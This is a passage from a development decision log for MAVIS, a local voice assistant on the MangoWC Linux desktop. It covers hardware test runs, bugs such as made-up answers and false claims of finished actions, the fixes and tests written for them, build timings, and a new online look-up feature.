- **A longer memory alone** (15 s): it worked, but it left MAVIS's voice under-measured at the start of a reply.

**Evidence:**
- **Reasoned:** from the run's log, as above.
- **Proven:**
  - 346 + 349 tests pass. These include MAVIS getting louder after a quiet passage (fails without the floor), MAVIS starting over the user without pausing itself, "Update removed a lot" heard as its own voice while a different question about the same packages is not, and the new read-only commands.
  - A dry run with a stand-in model:
    - a question's reply is spoken after one completion;
    - a chosen look-up is acted on;
    - a volume change chosen for a question becomes words;
    - a command is handed over;
    - something to do still gets a forced call.
  - Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the seventeenth hardware run, and how often the built-in model now answers a question in words that needed a look-up.

---

## 93. The seventeenth run: answers made up, a question dropped, and MangoWC

**What happened:** a 6-minute run on MangoWC, a debug build again. Answers were fast (0.5 to 2 s) but often wrong, and I caused most of it:

1. **Questions were answered without being looked up** (my §92 change). Left free to reply, the built-in model made answers up:
   - "The packages updated were: pacman, systemctl, upower, sensors, nvidia-smi, checkupdates": the tools list from the facts.
   - "0 packages pending, 12 could be updated", then "pacman, systemctl and upower" as the three updates.
   - "mango desktop environment, used by Arch Linux"; "What about CUDA?" got a definition instead of the update.
   §87 and §85 had already found that a question answered from facts that don't hold the answer is worse than a slower right one.
2. **Its first real question was dropped as not said to it.** Called by name, then asked 12 seconds later. The 15-second window was timed from when the transcript came back, after a 6-second sentence and its transcription. It's meant to be timed from when the user started speaking.
3. **It said their words back:** "Mavis." to "Mavis.", and "I asked you a question before. What was it?" to "Mavis, I asked you a question before."
4. **Nothing worked on windows.** MAVIS had no window tracker for MangoWC, so it saw no windows: "Firefox isn't open", and "switching workspaces isn't supported on this desktop".
5. **"Open Firefox on workspace 2" became "move Firefox to workspace 2"**, which failed because it wasn't open.
6. **"No" to running a command came out as "Okay, I'll keep it open then."** The cancel note said only "it was cancelled", and the wording copied an example about closing Firefox.
7. **Its own voice paused it twice in one reply** (both recognised as its own, then resumed after 5 s). The microphone clipped 6 times ("Input at 1.25× full scale").

**Decision:**
- **Questions pick first again.** A look-up picked for a question is used at once, without thinking. An action that changes something is answered in words from the facts. A command goes to the work model, as before §92.
- **Who it's said to is timed from when they started speaking:** since MAVIS spoke, since it was named (now marked when that sentence ended), and since they last spoke to it.
- **A reply that is their words back** is asked for again from the same model: all of it, or six of their words in a row. Notes from MAVIS aren't checked.
- **MangoWC:** windows are read from `mmsg get all-clients` (appid, title, pid, the first tag as the workspace, focus, id). Switching uses `mmsg dispatch view,N,0`, moving `tag,N,0 client,<id>`, full screen `togglefullscreen client,<id>` and closing `killclient client,<id>`. `mmsg get` runs without asking.
- **Moving an app that isn't open to a workspace switches there and opens it,** told as "open X on workspace N".
- **A "no" names what wasn't done:** "They said no, so you didn't run …. Nothing ran."

**Considered:**
- **Keeping §92's one step and adding a rule against answering from the tools list:** that patches one made-up answer. The built-in model would still answer what it hasn't looked up.

**Evidence:**
- **Measured:** from the log, as above.
- **Proven:**
  - 348 + 351 tests pass, including the cancel note naming the command, an app that isn't open opened on the workspace, and mango's client list read with workspaces and ids.
  - A dry run with a stand-in model: a picked look-up is used for a question; a volume change picked for a question becomes words; a command is handed over; something to do still gets a forced call.
  - The parroting check passes on the run's two cases, and lets "The battery percentage is 79%" and "Firefox is open on workspace 2" through.
  - Clippy shows the same 25 warnings; ruff is clean.
- **Reasoned, not run:** the client fields come from published `mmsg get all-clients` output. The dispatch names (`view`, `tag`, `togglefullscreen`, `killclient`) and their tag-number arguments follow mango's key-binding functions, but haven't been run on a mango session.

---

## 94. A full sweep before moving on

**What happened:** asked to go through all of MAVIS before moving on, I read every part a request passes through, plus the UI and the system parts beside it:
- hearing (capture, VAD, who it was said to);
- the planner, the permission gate, the executor and speech queue;
- the context engine and working memory;
- the worker bridge, and the worker (request handling, both models, prompts, speech in and out);
- the orb, system state, the platform tracker, hotkeys and the file watcher.

Found:

1. **A command blocked everything said meanwhile.** The executor ran plans one after another on its event loop, so while a command ran (up to 30 s), "one moment" and any other reply waited behind it.
2. **"One moment" was cancelled by choosing a command.** Choosing a command counted as the answer. A command that then ran for seconds left MAVIS silent, and the notes telling its result didn't say which request they answered.
3. **The conversation fell out of memory after about ten exchanges.** Every reply's worker response, and the completion of every spoken line, took one of the 50 slots, though nothing reads them back. Working memory was also written to disk every 2 seconds by the screen poll.
4. **The orb flashed green (working) before every reply,** even when MAVIS was only about to speak. **Listening and idle were the same blue.**
5. **A 1.2-second flourish after each answer held back whatever was queued next.** In the run, a question waited 3 seconds after "I'm here".
6. **The 20 seconds to answer "Shall I?" started when the action was held,** not when the question had been said. In the run, 15 of them were gone before the user could answer.
7. **MAVIS's name in passing stayed in the request:** "how many packages are pending, Mavis?" was answered as "pending for Mavis".
8. **The system fact said "Tools installed: pacman, systemctl, …"**, which was read back as a list of updated packages.
9. **Background projects were added only when the request matched a list of phrases,** against the rule that no phrase list decides understanding.
10. **"One moment" lines went into the searchable memory.**
11. **File changes in Downloads were published as screen context:** every download logged a parse warning.
12. **Typed requests were missing from the conversation the model sees** (no "text").
13. **Comments in the wrong places:** four doc comments sat on the wrong function. One block still said speech could never reach a command, which hasn't been true since run_command.

**Decision:**
- **Plans that do something run in their own task, one at a time; plans that only speak are queued at once, in order.**
- **Choosing a command doesn't stop "one moment".** Notes, and answers from memory, carry the request's id, and their spoken answer stops it. "Stop" ends it at once.
- **The conversation memory keeps what was said, MAVIS's plans and what commands printed.** It's saved when that changes, at most once a second.
- **Green only while something is done. Listening is teal.**
- **The flourish ends as soon as more is queued.**
- **The answer window restarts when the voice finishes saying the question,** once per question.
- **The name in passing comes out of the request,** with its question mark or full stop kept; "the MAVIS project" keeps it.
- **The fact reads "Commands available for run_command: …".**
- **The projects line is added for every request,** three at most, and the model decides whether it matters.
- **Asides stay out of recall; file events stay out of the screen context, and are logged at debug level; typed requests carry their text.**
- **Every misplaced comment is moved to its function,** and the stale block is rewritten.
- **A worked example of a "no"** is added to the outcome examples.

**Checked and left as they are:**
- **The worker answers requests one at a time on its language model:** both models share one graphics card, and speech in and out have their own threads.
- **The bridge sends requests in order:** the bus holds 256 events, far more than arrive during a reply.
- **Locking the screen uses loginctl,** which needs a locker that listens to it (most shells do).

**Evidence:**
- **Reasoned:** from reading the code paths above, and the last run's log for 5 and 6.
- **Proven:**
  - 353 + 356 tests pass. These include speech not held behind a 2-second command, "one moment" still coming after a command is chosen, the answer window restarting once when the question is heard, the name in passing removed while "the MAVIS project" keeps it, and only the conversation taking memory slots. The first two fail on the old code.
  - Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the eighteenth hardware run.

---

## 95. The eighteenth run: not listening, an old screen, and the same answer twice

**What happened:** a 2-minute run on MangoWC (a debug build again), after the microphone was turned down a step as I had suggested.

1. **It seemed not to listen.** Turned down, the user's speech often stayed under the 0.075 start minimum. The too-quiet warning fired within 20 seconds: bursts well above the room, never heard as speech. My advice to lower the mic caused it, and the minimums were set for the old level.
2. **No window tracker on MangoWC.** `mmsg get all-clients` didn't answer the way the detection expected. Nothing said why, so the log can't tell what it returned.
3. **"You're already on workspace 1", then "You're on workspace 2", with no tracker running.** Working memory restores the last run's screen (windows, workspace, project) from disk, and nothing replaced it.
4. **"Mavis." got the previous answer again, word for word:** "Yes, that's correct. You're on workspace 2."
5. **The teal listening orb:** the user preferred the old blue.

**Decision:**
- **Speech starts above 0.05 and ends below 0.04** (from 0.075 and 0.06), and an utterance needs a peak of 0.07 (from 0.10). The room-relative part still decides in a noisier room. Confirmation frames and the worker's own speech check keep noise out.
- **mmsg's answer is read as a list, or an object holding one.** On mango, a failed detection logs what mmsg printed and its exit code.
- **A new run forgets the last run's screen;** the name and stored facts stay.
- **A reply that repeats MAVIS's own last reply, after the user spoke, is asked for again** from the same model, like one that repeats the user.
- **Listening is blue again.**

**Evidence:**
- **Measured:** the run's log, as above (speech starts at 0.08–0.21 and the too-quiet warning after the mic was lowered).
- **Proven:**
  - 355 + 358 tests pass. These include speech at 0.065 over a 0.01 room being heard (fails with the old minimums), the room alone not being heard, a new session keeping the name but not the old screen, and mango's list read as an object too.
  - The repeat check catches the run's case and lets a new answer through.
  - Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the nineteenth hardware run. What mmsg prints on this machine is still unknown.

---

## 96. mmsg checked by hand

**What happened:** after §95, the user ran `mmsg` directly.
- `get all-clients` answers `{"clients":[...]}` (an object, which §95 already reads).
- `dispatch view,2,0` and `dispatch togglefullscreen client,8` worked and answered `{"success":true}`.
- `dispatch killclient` on a window that wasn't there answered `{"error":"no client found"}`, **with exit status 0**. MAVIS took the exit status as the result, so it would have said a failed mango action was done.

**Decision:** for mango, an action worked only when mmsg answers `"success": true`.

**Evidence:**
- **Measured:** the user's mmsg output above.
- **Proven:** 357 + 360 tests pass. These include a success and a failure read from mmsg's answer, and the client list read as `{"clients":[...]}`. Clippy shows the same 25 warnings.
- **Not yet run:** moving a window (`tag,N,0 client,<id>`) and closing one, on mango.

---

## 97. The release build took minutes to start

**What happened:** the user started the release build twice, and stopped it both times before MAVIS ran. Two separate things made it slow:

1. **Every run rebuilt all ~140 dependencies,** in release and earlier in debug. A second build with nothing changed should finish in under a second, as it does here (0.12 s). Something on the user's machine keeps invalidating Cargo's cache. That cause can't be seen from here.
2. **The last step, MAVIS itself, used full link-time optimisation** (`lto = true`).

**Decision:** no link-time optimisation in release builds. The core's heavy work (speech and the language models) runs in the Python worker, so LTO buys little. The cache problem is diagnosed on the user's machine first.

**Evidence:**
- **Measured, rebuilding MAVIS alone on 2 cores:**

  | Setting | Time |
  |---|---|
  | Full LTO | 1 min 55 s |
  | Thin LTO | 1 min 27 s |
  | No LTO | 1 min 10 s |

  A rebuild with nothing changed takes 0.12 s.
- **Not yet known:** why the user's dependencies rebuild on every run.

---

## 98. Second sweep: fixes that stay fixed

**What happened:** the eighteenth run showed the same kinds of bugs as before:
- **Multi-step requests stopped early.** Firefox wasn't made full screen; Timeshift wasn't opened after the workspace switch. After each part, the built-in model was asked "is any of it left?", and it often said no.
- **False claims.** It said "I've opened Firefox… and made it full screen" when only part of that ran, and "I've tried… but it's not working" in a reply where nothing had run.
- **Questions forced into actions.** "Is your speech model loaded?" became a list of system updates: a question had to pick a function.
- **Guessing about the internet.** It made up a film's release date and ticket prices.
- **Corrections taken for chat.** "No, it's not full screen" did nothing.
- **Its name dropped as the object.** "Can you open Mavis?" became "can you open?".

These kept coming back because each fix was checked once, by hand, and nothing failed when a later change undid it.

**Decision:** each bug is fixed where it starts, and gets a test that fails if it comes back.
- **Every part is picked at once.** The model makes one call for each part, in order, up to three, so nothing is left for a check to judge. The core runs them in turn, each after the one before worked. After an app is launched, the next part waits up to 8 s for its window. When everything has run, all of it is told once. If a part fails, the parts before it and the failure are told, and nothing after it runs. The "is any of it left?" check is gone.
- **A question can pick "answer".** For a question, the pick is "answer" or calls. "Answer", or an action that changes something, is answered in words; a look-up is used. Something to do still gets calls only.
- **What it can't do is in the rules.** It can't look anything up on the internet yet, so it says so instead of guessing. It never says it did or tried something the conversation doesn't show. A reply that claims that anyway, when nothing ran, is worded again.
- **A complaint that something wasn't done counts as "do".**
- **Its name only goes after a comma** ("open alpha, Mavis."). Without a comma, it may be what's meant.

**Evidence:**
- **Proven:** 361 + 364 Rust tests pass, including:
  - every part runs in order and the window is waited for;
  - a failed part stops the rest and nothing unreached is told;
  - a new request drops the parts left;
  - each part keeps its own call;
  - "can you open Mavis?" is kept.
  All four grammars parse in llama.cpp. Clippy shows the same 25 warnings; ruff is clean.
- **Reasoned:** picking every call at once is one model step where there were up to three judgements, so the 1.7B has fewer chances to stop early.
- **Not yet run:** the nineteenth hardware run.

---

## 99. Looking things up online, where you are from your connection

**What happened:** asked for a film's release date and ticket prices, MAVIS made both up. §98 had it say it can't look things up instead. That stops the guessing, but the user expects the answer: the exact date, and the price where they are, worked out from their internet connection.

**Decision:** a `look_up_online` action. It's a look-up, so a question uses it straight away.
- **The search.** The worker searches DuckDuckGo's plain HTML page, with the lite page as a fallback. It reads the top two results and keeps the parts of each page that share the most words with the search. Then the model answers from that. If it found nothing useful, the model may search again with better words, up to three steps in all. If the search fails, MAVIS says it couldn't look it up, and never guesses.
- **Where they are.** This comes from the connection: city, region, country and currency from ipapi.co, or ipinfo.io as a fallback. It's fetched during a look-up, kept on disk and fetched again after six hours. Once known, it's in the facts, so a search for a price or the weather can name the city. Before any look-up, the system's time zone gives a first idea, with nothing fetched.
- **Only when asked.** Nothing goes online unless a request needs it. The search words go to DuckDuckGo and the connection's address to the location service. The logs keep the number of words, not the search.
- Standard library only: no new dependencies.

**Evidence:**
- **Proven:**
  - A test sends the search with the request it belongs to, tells what was found, says so when nothing was found, and drops a result for an earlier request.
  - The result parser reads both DuckDuckGo page formats and skips adverts, checked on sample pages.
  - 362 + 365 Rust tests pass. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** live searches. DuckDuckGo and the location services can't be reached from where this was built, so the first real check is on the user's machine. If DuckDuckGo starts refusing the plain pages, the parser is the place to look.

---

## 100. The personality never showed

**What happened:** the user has never heard the cheeky sidekick from §84 in a hardware run. Three things kept it out:
1. **The cleanup dropped its jokes.** `tidy` removed any sentence with "I'll" or "let me" in it, meant for promises like "I'll check". That also dropped "Ha, I'll pretend I didn't hear that", one of the personality's own examples.
2. **Most of what MAVIS says is a report** of something done, and the worked examples it copies were flat ("I've opened Files.").
3. **The personality sat at the top of a long prompt**, above twenty rules, the tool list and the facts. The 1.7B model mostly follows what it read last.

**Decision:**
- **`tidy` drops only a promise to do something** ("I'll open…", "let me check…"), the same test `promise_only` uses. A joke with "I'll" in it stays.
- **The report examples sound like MAVIS** ("Files is open, all yours."), with the facts unchanged. The note asking for a report says: warm with a cheeky touch when it went fine, plain when it didn't.
- **The voice is said again at the very end of the prompt**, after the facts.

**Evidence:**
- **Proven:**
  - `tidy` keeps "Ha, I'll pretend I didn't hear that." and still drops "I'll check again later."
  - "I'll open the file manager." is still caught as a promise to act.
  - The prompt ends with the voice line.
- **Not yet run:** how it sounds on the user's machine.

---

*Maintained alongside `PHASES.md`. When a decision is made or a problem is solved, add an entry here in the same change.*